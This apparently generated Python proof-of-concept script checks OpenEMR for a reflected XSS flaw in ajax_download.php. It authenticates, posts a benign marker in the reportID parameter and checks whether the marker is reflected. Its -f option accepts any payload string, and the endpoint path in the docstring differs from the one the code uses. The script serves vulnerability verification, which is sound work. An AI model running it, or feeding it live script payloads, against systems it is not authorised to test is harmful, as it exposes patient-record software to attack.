#!/usr/bin/env python3
"""
Synthesized PoC for CVE-2026-33912
OpenEMR prior to 8.0.0.3 -- Reflected XSS in ajax_download.php (CWE-79)

Endpoint: /custom/ajax_download.php
Method:   POST
Mechanism: The reportID POST parameter is read and echoed in error responses
           without proper HTML encoding. A benign test marker is sent and
           checked for reflection to confirm the vulnerability.

Read/confirm path ONLY -- detects the XSS via reflection of a unique marker.
It does NOT execute JavaScript or perform any destructive action.

Source: https://github.com/openemr/openemr/security/advisories/GHSA-cpph-949w-w79v

Exit codes:
  0 -- XSS confirmed (probe marker reflected in response)
  2 -- exploit ran but XSS not confirmed
  3 -- environment error (network, missing args, auth failure)
"""
import argparse
import os
import sys
import random
import string
from urllib.parse import urljoin

import requests

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


def generate_marker():
    suffix = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    return "<xss_amender_" + suffix + ">"


def main():
    parser = argparse.ArgumentParser(description="CVE-2026-33912 XSS PoC (read/confirm only)")
    parser.add_argument("-t", "--target", default=None, help="OpenEMR base URL")
    parser.add_argument("-u", "--user", default="admin", help="Username")
    parser.add_argument("-P", "--password", default=None, help="Password")
    parser.add_argument("--site", default="default", help="Site ID")
    parser.add_argument("-f", "--probe-file", default=None,
                        help="XSS probe payload (default: auto-generated marker)")
    args = parser.parse_args()

    target = args.target or os.environ.get("AMENDER_TARGET", "")
    password = args.password or os.environ.get("AMENDER_PASSWORD", "")
    if not target:
        print("[!] Target required via --target or AMENDER_TARGET env var", file=sys.stderr)
        sys.exit(3)
    if not password:
        print("[!] Password required via --password or AMENDER_PASSWORD env var", file=sys.stderr)
        sys.exit(3)

    target = target.rstrip("/")
    session = requests.Session()

    print("[*] Authenticating to " + target + " as " + args.user)
    login_url = urljoin(target + "/", "interface/main/main_screen.php?auth=login&site=" + args.site)
    login_data = dict(
        new_login_session_management="1",
        authProvider="Default",
        authUser=args.user,
        clearPass=password,
        languageChoice="1",
    )
    try:
        resp = session.post(login_url, data=login_data, timeout=30,
                            allow_redirects=True, verify=False)
    except requests.RequestException as e:
        print("[!] Login request failed: " + str(e), file=sys.stderr)
        sys.exit(3)

    if "login_screen.php" in resp.url or "Invalid username or password" in resp.text:
        print("[!] Authentication failed -- redirected to login", file=sys.stderr)
        sys.exit(3)
    if resp.status_code != 200:
        print("[!] Authentication returned HTTP " + str(resp.status_code), file=sys.stderr)
        sys.exit(3)
    print("[+] Authentication successful")

    tabs_url = urljoin(target + "/", "interface/main/tabs/main.php?site=" + args.site)
    try:
        session.get(tabs_url, timeout=30, verify=False)
    except requests.RequestException:
        pass

    marker = args.probe_file if args.probe_file else generate_marker()
    print("[*] Using XSS probe marker: " + marker)

    vuln_url = urljoin(target + "/", "interface/super/rules/controllers/ajax_download.php?site=" + args.site)
    post_data = {
        "reportID": marker,
        "ruleID": "test_rule",
        "provider_id": "1",
    }
    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        "Referer": urljoin(target + "/", "interface/main/tabs/main.php"),
        "X-Requested-With": "XMLHttpRequest",
    }

    print("[*] Sending XSS probe to " + vuln_url)
    try:
        resp = session.post(vuln_url, data=post_data, headers=headers,
                            timeout=30, verify=False)
    except requests.RequestException as e:
        print("[!] Exploit request failed: " + str(e), file=sys.stderr)
        sys.exit(3)

    body = resp.text
    print("[*] Response status: " + str(resp.status_code) + ", length: " + str(len(body)) + " chars")
    print("----- RESPONSE BODY -----")
    print(body[:2000] if len(body) > 2000 else body)
    if len(body) > 2000:
        print("[... truncated ...]")
    print("----- END RESPONSE -----")

    if marker in body:
        print("[+] CONFIRMED: XSS in reportID parameter -- marker reflected: " + marker)
        sys.exit(0)

    encoded_marker = marker.replace("<", "&lt;").replace(">", "&gt;")
    if encoded_marker in body:
        print("[-] Marker found but HTML-encoded -- XSS mitigated")
        sys.exit(2)

    print("[-] Probe marker not found in response -- XSS not confirmed")
    sys.exit(2)


if __name__ == "__main__":
    main()
